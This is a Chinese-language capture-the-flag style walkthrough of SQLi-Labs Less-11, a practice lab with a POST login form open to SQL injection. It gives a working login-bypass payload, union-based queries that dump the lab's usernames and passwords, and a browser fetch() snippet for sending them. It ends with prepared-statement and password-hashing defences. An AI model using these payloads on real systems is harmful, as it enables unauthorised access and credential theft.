# SQLi-Labs Less-11 POST 联合注入 通关笔记

> 前 10 关都是改 URL 参数（GET）。
>
> **L11 换成了登录表单（POST）——参数藏在请求体里。**
>
> 但它又回到了"有回显位"，所以 union 又能用了。

---

## 一、先搞清楚：为什么 L11 又有回显位了

### 1.1 一个常见误解

很多人以为：

```
L5 没回显
L6 没回显
L7 没回显
...
→ 后面都没回显？
```

**错。**

**L11 又有了：**

```php
if($row){
    echo 'Your Login name:'. $row['username'];   // ← 数据被打印
    echo 'Your Password:' .$row['password'];
}
```

### 1.2 回显位由什么决定

**由这一关的 PHP 代码决定，不是关卡序号。**

| 关卡 | 代码里有 `echo $row[...]` 吗 | 有回显位 |
| --- | --- | --- |
| L1~L4 | ✅ 有 | ✅ |
| L5、L6 | ❌ 没有 | ❌ |
| L7 | ❌ 没有 | ❌ |
| L8 | ❌ 没有 | ❌ |
| L9、L10 | ❌ 没有 | ❌ |
| **L11** | ✅ **有** | ✅ |

### 1.3 结论

> **判断用什么方法，先看这一关的代码，别看关卡号。**

---

## 二、这关在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-11 (POST - Error Based - Single Quotes - String) |
| 地址 | `http://localhost/sqli-labs/Less-11/` |
| 传参 | **POST** |
| 参数名 | `uname`、`passwd` |
| 类型 | 字符型注入（单引号） |
| 有回显位 | ✅ **有** |

### 2.1 页面

一个登录框：

```
Username: [        ]
Password: [        ]
[ Submit ]
```

### 2.2 后台 SQL

```php
$uname  = $_POST['uname'];
$passwd = $_POST['passwd'];

$sql="SELECT username, password FROM users
      WHERE username='$uname' and password='$passwd' LIMIT 0,1";
```

**注意：两个参数，两个引号包裹。**

### 2.3 输出逻辑

```php
if($row){
    echo 'Your Login name:'. $row['username'];
    echo 'Your Password:' .$row['password'];
}
```

**有回显位 → 可以用 union。**

---

## 三、POST 和 GET 的区别

| | GET（L1~L10） | **POST（L11）** |
| --- | --- | --- |
| 参数在哪 | URL 的 `?id=` | **请求体里** |
| 怎么看 | 地址栏直接看 | 要抓包 |
| 怎么改 | 改地址栏 | 改表单 / 抓包 |
| 参数个数 | 1 个 | **2 个** |
| 安全吗 | 不安全 | **同样不安全** |

**POST 只是"藏起来"，不是"加密"。抓个包就看到了。**

---

## 四、怎么发 POST 请求（三种方式）

### 方式一：浏览器 Console（最快，不用 Burp）

**F12 → Console → 粘贴：**

```js
fetch('/sqli-labs/Less-11/',{
  method:'POST',
  headers:{'Content-Type':'application/x-www-form-urlencoded'},
  body:'uname='+encodeURIComponent("-1' union select 1,2 -- ")+'&passwd=x&submit=Submit'
}).then(r=>r.text()).then(t=>document.body.innerHTML=t)
```

**回车，页面直接变成结果。**

### 方式二：Burp 抓包

1. 浏览器设代理（127.0.0.1:8080）
2. 页面上随便填，点 Submit
3. Burp 拦到请求
4. 在下方参数区把 `uname` 改成 payload
5. Forward

### 方式三：DevTools 里改表单

**F12 → 选中 `input[name=uname]` → 双击 `value` 修改 → 点 Submit。**

**只能改一次，改完页面就刷新了。**

---

## 五、我的解题步骤

### 步骤 1：先正常登录试试

```
uname=admin
passwd=admin
```

**我先试了 `admin` / `x`，报错（因为密码不对）。**

### 步骤 2：万能登录

```
uname=1' or 1=1 -- 
passwd=x
```

**注意 `--` 后面有一个空格。**

**结果：**

```
Your Login name:Dumb
Your Password:Dumb
```

**登录成功了——第一条用户被"选中"了。**

### 步骤 3：找回显位

```
uname=-1' union select 1,2 -- 
passwd=x
```

**结果：**

```
Your Login name:1
Your Password:2
```

**两列都显示。**

### 步骤 4：爆库名

```
uname=-1' union select database(),version() -- 
passwd=x
```

**结果：**

```
Your Login name:security
Your Password:5.7.26
```

### 步骤 5：爆表名

```
uname=-1' union select 1,group_concat(table_name)
from information_schema.tables where table_schema=database() -- 
passwd=x
```

**结果：**

```
Your Login name:1
Your Password:emails,referers,uagents,users
```

### 步骤 6：爆字段名

```
uname=-1' union select 1,group_concat(column_name)
from information_schema.columns
where table_name='users' and table_schema=database() -- 
passwd=x
```

**结果：**

```
Your Login name:1
Your Password:id,username,password
```

### 步骤 7：爆数据

```
uname=-1' union select 1,group_concat(username,0x3a,password) from users -- 
passwd=x
```

**结果：**

```
Your Login name:1
Your Password:Dumb:Dumb,Angelina:I-kill-you,Dummy:p@ssword,
secure:crappy,stupid:stupidity,superman:genious,batman:mob!le,
admin:admin,admin1:admin1,admin2:admin2,admin3:admin3,
dhakkan:dumbo,admin4:admin4
```

**14 条全部拖出来。**

---

## 六、原理分析

### 6.1 注入点在哪

```sql
SELECT username, password FROM users
WHERE username='$uname' and password='$passwd' LIMIT 0,1
       └────┬────┘              └────┬────┘
         注入点 1                注入点 2
```

**两个参数都可以注入。**

**但习惯上打 `uname`，然后用注释把 `password` 那段废掉。**

### 6.2 为什么要注释掉 password

```sql
-- 不加注释
WHERE username='1' or 1=1' and password='$passwd' LIMIT 0,1
                                          ↑
                                     这里引号对不上

-- 加注释
WHERE username='1' or 1=1 --  ' and password='...' LIMIT 0,1
                         ↑
                    后面全废掉
```

### 6.3 为什么 `passwd` 随便填

**因为 `and password='$passwd'` 整段被注释掉了。**

**填 `x`、填 `1`、留空都行。**

### 6.4 为什么 `-1` 能让你看到 union 的结果

```sql
-- uname = -1' union select 1,2 -- 
WHERE username='-1' UNION SELECT 1,2 -- ' and password='x' LIMIT 0,1
```

**`username='-1'` 查不到任何用户，于是只剩 union 的结果。**

---

## 七、踩坑记录

### 坑 1：`--+` 在代码里拼会失效

**我实测了两次：**

| 写法 | 结果 |
| --- | --- |
| `--+`（被编码成 `%2B`） | ❌ 注释失效，报语法错 |
| `-- `（结尾空格，编码成 `+`） | ✅ 有效 |

**原因：**

```
自己拼 URL/body 时：
  "--+"   →  编码后 --%2B  →  PHP 解码成 "--+"  →  字面加号，不是空格
  "-- "   →  编码后 --+    →  PHP 解码成 "-- "  →  空格 ✅
```

**在 Burp 里手打 `--+` 是有效的**（Burp 原样发送，PHP 解码 `+` 成空格）。

**坑在"自己拼字符串"的时候。**

### 坑 2：以为 POST 更安全

**POST 只是把参数从 URL 挪到 body。**

**抓包一样看得见，注入一样好使。**

### 坑 3：`passwd` 字段不填

**有些情况下表单校验会拦。**

**保险起见填个 `x`。**

### 坑 4：两个参数都注入

**可以，但没必要。**

**打 `uname` + 注释，最干净。**

---

## 八、十一关"回显位"总表

| 关卡 | 闭合 | 传参 | 有回显位 | 方法 |
| --- | --- | --- | --- | --- |
| L1 | `'` | GET | ✅ | union |
| L2 | 无 | GET | ✅ | union |
| L3 | `')` | GET | ✅ | union |
| L4 | `")` | GET | ✅ | union |
| L5 | `'` | GET | ❌ | 盲注/报错 |
| L6 | `"` | GET | ❌ | 盲注/报错 |
| L7 | `'))` | GET | ❌ | 写文件 |
| L8 | `'` | GET | ❌ | 布尔盲注 |
| L9 | `'` | GET | ❌ | 时间盲注 |
| L10 | `"` | GET | ❌ | 时间盲注 |
| **L11** | **`'`** | **POST** | ✅ | **union** |

### 8.1 看出来的规律

```
有回显位：L1~L4、L11
没回显位：L5~L10
```

**不是"越往后越难"，是"作者换着花样出题"。**

### 8.2 判断方法（三步）

```
第 1 步：看代码里有没有 echo $row['xxx']
         ├─ 有 → 能用 union
         └─ 没有 → 继续看

第 2 步：看有没有 mysqli_error()
         ├─ 有 → 报错注入
         └─ 没有 → 继续看

第 3 步：看页面有没有两种状态
         ├─ 有 → 布尔盲注
         └─ 没有 → 时间盲注
```

### 8.3 一个实用技巧

**打开 `Less-XX/index.php`，搜 `echo`：**

| 搜到 | 说明 |
| --- | --- |
| `echo $row['username']` | 有回显位 |
| `echo 'You are in'` | 没回显位 |
| `print_r(mysqli_error(...))` | 有报错输出 |

**三十秒就能判断这关该怎么打。**

---

## 九、防御怎么写

### 9.1 预编译（根本解）

```php
$stmt = $mysqli->prepare(
    "SELECT username, password FROM users WHERE username=? AND password=? LIMIT 0,1"
);
$stmt->bind_param('ss', $uname, $passwd);
$stmt->execute();
```

**两个参数都要绑定，一个都不能漏。**

### 9.2 密码不能明文比对

**L11 的 SQL 是：**

```sql
WHERE username='$uname' and password='$passwd'
```

**密码直接存明文。**

**正确做法：**

```php
// 注册时
$hash = password_hash($password, PASSWORD_DEFAULT);

// 登录时
$stmt = $pdo->prepare("SELECT id, password FROM users WHERE username = ?");
$stmt->execute([$username]);
$user = $stmt->fetch();

if ($user && password_verify($password, $user['password'])) {
    // 登录成功
}
```

**注意：先用用户名查出 hash，再在 PHP 里比对——SQL 里根本不出现密码。**

### 9.3 登录失败不要区分原因

```php
// 错误
if (!$user_exists) echo "用户名不存在";
else echo "密码错误";

// 正确
echo "用户名或密码错误";
```

### 9.4 其他

| 措施 | 作用 |
| --- | --- |
| 失败次数限制 | 防爆破 |
| 验证码 | 防自动化 |
| 日志记录 | 发现异常 |

---

## 十、总结

### 本关要点

| 要点 | 内容 |
| --- | --- |
| 传参 | POST（`uname` / `passwd`） |
| 闭合 | `'` |
| 回显位 | **有**（所以又可以用 union） |
| 技巧 | `-- ` 注释掉 password 段 |
| 结果 | 14 条账号密码 |

### 一句话

> **L11 又回到"有回显"了——因为作者把 `echo $row[...]` 加回来了。**
>
> **判断方法看代码，不看关卡号。**

### 一个重要认知

> **回显位不是"难度等级"，是"这一关的设计"。**
>
> **有回显 → union；没回显 → 盲注；能写文件 → getshell。**
>
> **这三个是并列的，不是递进的。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [sqli-labs php7 兼容版](https://github.com/happygongzhuo/sqli-labs-php7)
- [OWASP: SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP: Password Storage Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html)
